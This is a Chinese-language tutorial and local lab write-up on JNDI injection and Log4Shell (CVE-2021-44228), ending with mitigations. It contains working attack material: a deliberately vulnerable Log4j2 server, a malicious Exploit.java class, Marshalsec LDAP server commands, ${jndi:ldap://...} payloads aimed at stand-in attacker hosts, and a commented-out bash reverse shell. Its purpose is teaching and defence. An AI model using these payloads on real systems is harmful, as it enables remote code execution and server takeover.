# **什么是 JNDI**

> 要理解 JNDI 注入，首先要明白 **JNDI** 是什么。

**JNDI（Java Naming and Directory Interface）**：是 Java 提供的一个 API，它允许 Java 客户端通过一个统一的接口来**发现和查找**数据和对象（通过“命名服务”与“目录服务”）。

**打个比方**：JNDI 就像一个计算机里的“资源管理器”或“电话簿”。你不需要知道一个文件在磁盘上的具体物理路径，也不需要知道一个人的具体住址，你只需要通过一个名字（比如 `config.properties` 或 “张三”），JNDI 就能帮你找到它。

> **支持的服务**：JNDI 可以对接多种服务，其中与注入最相关的是：

- **RMI**：Java 的远程方法调用。
- **LDAP**：轻量级目录访问协议。`详见LDAP注入`

- **DNS**：域名系统。
- **CORBA**：通用对象请求代理体系结构。

在 JNDI 中，你可以使用一个类似于 URL 的字符串（称为 **JNDI 名称**）来查找资源，例如：

- `rmi://evil-server.com:1099/ExploitObject`
- `ldap://attacker-control.com:1389/cn=malicious,dc=example,dc=com`

> `tips:`
>
> **RMI** 的全称是 **Remote Method Invocation**->**远程方法调用**。
>
> 它是一种允许一个**Java虚拟机（JVM）** 上的对象调用另一个**Java虚拟机（JVM）**（通常在不同的计算机上）上的对象的方法的机制。简单来说，RMI 让你能够像调用本地对象的方法一样，去调用远程机器上的对象方法。
>
> RMI 是 Java 平台特有的，用于构建**分布式应用**的核心技术。

---

# **什么是 JNDI 注入**

> **JNDI 注入** 发生在当应用程序将**用户可控的、未经校验的输入**，直接拼接并传递给 `InitialContext.lookup()` 等 JNDI 查找方法时。
>
> ![1763035825196](images/1763035825196.png)

攻击者可以构造一个恶意的 JNDI 名称，指向一个由攻击者控制的服务器上的对象。当应用程序执行查找时，它会连接到这个恶意服务器，下载并实例化恶意对象，从而导致 **远程代码执行**。

`核心漏洞代码示例`

```java
// 危险的代码：直接使用用户输入进行 JNDI 查找
String userName = request.getParameter("userName"); // 用户可控的输入
InitialContext ctx = new InitialContext();
// 如果 userName 是 "rmi://evil.com/obj"，程序就会去连接 evil.com
Object obj = ctx.lookup(userName);
```

> 在上面的代码中，如果攻击者传入的 `userName` 参数是一个恶意的 RMI 或 LDAP URL，而非一个简单的用户名

---

# **JNDI 注入的攻击链**

> 一个完整的 JNDI 注入攻击通常涉及三个角色：

**存在漏洞的 Java 应用程序**：它执行了 `lookup(payload)`。

**攻击者控制的 JNDI 服务**（RMI 或 LDAP）。

**攻击者控制的 HTTP 服务**：用于托管恶意 Java Class 文件。

![1763036013068](images/1763036013068.png)

**(1)攻击投递**：攻击者向存在漏洞的应用程序发送一个精心构造的请求，其中包含恶意 JNDI URL，例如 `rmi://attacker-rmi.com:1099/Exploit`。

**(2)JNDI 查找**： vulnerable 应用程序接收到该输入，并执行 `InitialContext.lookup("rmi://attacker-rmi.com:1099/Exploit")`。

**(3)连接恶意 RMI 注册表**：应用程序根据 URL 去连接攻击者控制的 RMI 注册表服务器。

**(3)返回 Reference 对象**：攻击者的 RMI 注册表并不直接返回一个序列化对象（因为目标可能没有这个类），而是返回一个 `javax.naming.Reference` 对象。这个 `Reference` 对象指向了另一个地址（一个由攻击者控制的 HTTP 服务器），告诉应用程序：“你要的类在这个 HTTP 地址上，类名叫 `Exploit`，你去那里加载吧”。

**(4)加载恶意 Class**： 应用程序的 JNDI 服务提供商收到 `Reference` 后，会去指定的 HTTP 服务器请求加载 `http://attacker-http.com/Exploit.class` 这个字节码文件。

**(5)实例化与代码执行**： 应用程序将下载的 `Exploit.class` 加载到 JVM 中，并实例化该对象。在实例化过程中，其**静态代码块**、**构造函数** 或使用 `ObjectFactory` 的 `getObjectInstance` 方法会被执行，这些地方被攻击者预先写入了恶意代码（如 `Runtime.getRuntime().exec("calc.exe")` 或反弹 Shell 的命令），从而完成远程代码执行。

> **LDAP 的攻击流程与此类似，甚至更为直接，因为 LDAP 服务可以直接返回一个 Reference 对象。**

---

# **CVE-2021-44228**

> Log4Shell 是JNDI注入最著名的例子。
>
> https://www.cnblogs.com/wavesky/p/16212395.html

- **漏洞点**：在 Apache Log4j2 这个广泛使用的日志记录组件中，如果用户输入（如 HTTP User-Agent、表单数据等）被直接记录到日志，且输入形如 `${jndi:ldap://attacker.com/a}`，Log4j2 的**默认配置**会**解析并执行**这个查找。
- **触发方式**：`${jndi:ldap://attacker.com/a}` 这个字符串被记录到日志文件。
- **后果**：Log4j2 会执行 `JndiLookup.lookup("ldap://attacker.com/a")`，触发上述完整的攻击链条，导致 RCE。由于其触发极其简单且影响范围极广，该漏洞被评为 10 分满分。

---

# **漏洞复现**

## · 有漏洞的应用程序

```java
package com.vulnerable;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.ServerSocket;
import java.net.Socket;

public class VulnerableApp {
    
    private static final Logger logger = LogManager.getLogger(VulnerableApp.class);
    
    public static void main(String[] args) {
        System.out.println("Starting vulnerable Log4j2 server on port 8888...");
        
        try (ServerSocket serverSocket = new ServerSocket(8888)) {
            while (true) {
                // 等待客户端连接
                Socket clientSocket = serverSocket.accept();
                System.out.println("Client connected: " + clientSocket.getInetAddress());
                
                // 处理客户端请求
                new ClientHandler(clientSocket).start();
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    
    static class ClientHandler extends Thread {
        private Socket socket;
        
        public ClientHandler(Socket socket) {
            this.socket = socket;
        }
        
        @Override
        public void run() {
            try {
                BufferedReader reader = new BufferedReader(
                    new InputStreamReader(socket.getInputStream()));
                
                String inputLine;
                while ((inputLine = reader.readLine()) != null) {
                    System.out.println("Received: " + inputLine);
                    
                    // 这里是漏洞所在 - 直接记录不可信的用户输入
                    logger.error("User input: " + inputLine);
                    
                    // 如果输入包含JNDI lookup，就会触发漏洞
                    if (inputLine.contains("jndi")) {
                        logger.error("Potential JNDI lookup detected: {}", inputLine);
                    }
                }
                
                reader.close();
                socket.close();
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
    }
}
```

> 在Ubuntu 10.0.0.222:8888上运行

```bash
java -Dcom.sun.jndi.ldap.object.trustURLCodebase=true -Dcom.sun.jndi.rmi.object.trustURLCodebase=true -cp "target/classes:$(mvn dependency:build-classpath -Dmdep.outputFile=/dev/stdout -q)" com.vulnerable.ImprovedVulnerableApp
# Java 8u191+ 版本默认阻止远程类加载是为了安全，我们这里通过设置 trustURLCodebase=true 来复现漏洞
```

![1763040881910](images/1763040881910.png)

```bash
# 正常运行
Starting improved vulnerable Log4j2 server on port 8888...
Server IP: 10.0.0.222
Waiting for connections...

=== New connection from: /10.0.0.1:11180 ===

=== New connection from: /10.0.0.1:3059 ===
Reading data from /10.0.0.1:11180
Reading data from /10.0.0.1:3059
Line 1: GET / HTTP/1.1
Line 2: Host: 10.0.0.222:8888
Line 3: Connection: keep-alive
Line 4: Upgrade-Insecure-Requests: 1
Line 5: User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Line 6: Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Line 7: Accept-Encoding: gzip, deflate
Line 8: Accept-Language: zh-CN,zh;q=0.9
Line 9: 
```

## · 搭建恶意LDAP服务器和托管恶意类的HTTP服务器。

### 1. 安装和配置 Marshalsec

> Marshalsec 是一个常用的 JNDI 注入利用工具。

```bash
# 安装 Git 和 Gradle
sudo apt install -y git gradle

# 克隆 Marshalsec
git clone https://github.com/mbechler/marshalsec.git
cd marshalsec

# 编译
mvn clean package -DskipTests
```

![1763041637285](images/1763041637285.png)

### 2. 创建恶意 Java 类

> `/项目根目录/exploit/Exploit.java`

```java
public class Exploit {
    static {
        try {
            // 执行计算器（GUI）或创建文件作为证明
            String[] commands = {
                "/bin/bash", "-c", 
                "echo 'PWNED by Log4Shell' > /tmp/pwned.txt && " +
                "curl -s http://localhost:8080/pwned || " +
                "touch /tmp/pwned_success"
                //"bash -i <& /dev/tcp/10.0.0.222/1234 0<&1"也可bash反弹
            };
            
            // 对于 Windows 系统
            // String[] commands = {"calc.exe"};
            
            Runtime.getRuntime().exec(commands);
            System.out.println("Exploit executed successfully!");
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
    
    public Exploit() {
        System.out.println("Exploit object created!");
    }
}
```

> 编译恶意类：

```bash
javac Exploit.java
```

![1763041850584](images/1763041850584.png)

### 3. 启动HTTP服务器托管恶意类

> 在 exploit 目录启动 Python HTTP 服务器

```bash
cd ~/log4shell-demo/exploit
python3 -m http.server 8889 &
```

![1763041945505](images/1763041945505.png)

### 4. 启动恶意 LDAP 服务器

```bash
# 使用Marshalsec启动LDAP引用服务器
cd ~/marshalsec
java -cp target/marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer \
  "http://localhost:8889/#Exploit" 1389
```

![1763042066299](images/1763042066299.png)

> 这个 LDAP 服务器将在端口 1389 监听，当收到查询时，会指向我们托管在 8889 端口的恶意类。

## · 执行攻击

> 现在所有组件都已就绪：
>
> **--漏洞应用** - 在端口 `8888` 运行
>
> **--恶意 LDAP 服务器** - 在端口 `1389` 运行
>
> **--HTTP 服务器** - 在端口 `8889` 运行，托管恶意类

### 1. 发送攻击载荷

> 打开新的终端窗口，发送包含 JNDI lookup 的 payload：

```bash
telnet localhost 8888
# 然后在连接后输入
 ${jndi:ldap://localhost:1389/Exploit}
```

![1763042481405](images/1763042481405.png)

> 成功接收

![1763042506314](images/1763042506314.png)

### 2. 检查结果

![1763043308615](images/1763043308615.png)

> 产生了pwned.txt , 注入成功，换成bash反弹可控制服务器，log4jshell的名称就是这么来的

![1763043321080](images/1763043321080.png)

## · 观察攻击流程

> 在整个攻击过程中，观察各个终端的输出：

1. **漏洞应用终端**：会显示接收到 JNDI 请求
2. **LDAP 服务器终端**：会显示收到 LDAP 查询并返回引用
3. **HTTP 服务器终端**：会显示恶意类被下载的请求

---

# **JNDI注入防御**

## · 升级 Log4j2 版本

> 修改 `pom.xml` 使用安全版本：

```xml
<dependency>
    <groupId>org.apache.logging.log4j</groupId>
    <artifactId>log4j-core</artifactId>
    <version>2.17.1</version>
</dependency>
```

## · 使用系统属性禁用 JNDI

> 在运行应用时添加：

```bash
java -Dlog4j2.formatMsgNoLookups=true -cp target/classes com.vulnerable.VulnerableApp
```

## · 移除 JndiLookup 类

```bash
# 从 Log4j2 core JAR 中移除 JndiLookup 类
zip -q -d log4j-core-*.jar org/apache/logging/log4j/core/lookup/JndiLookup.class
```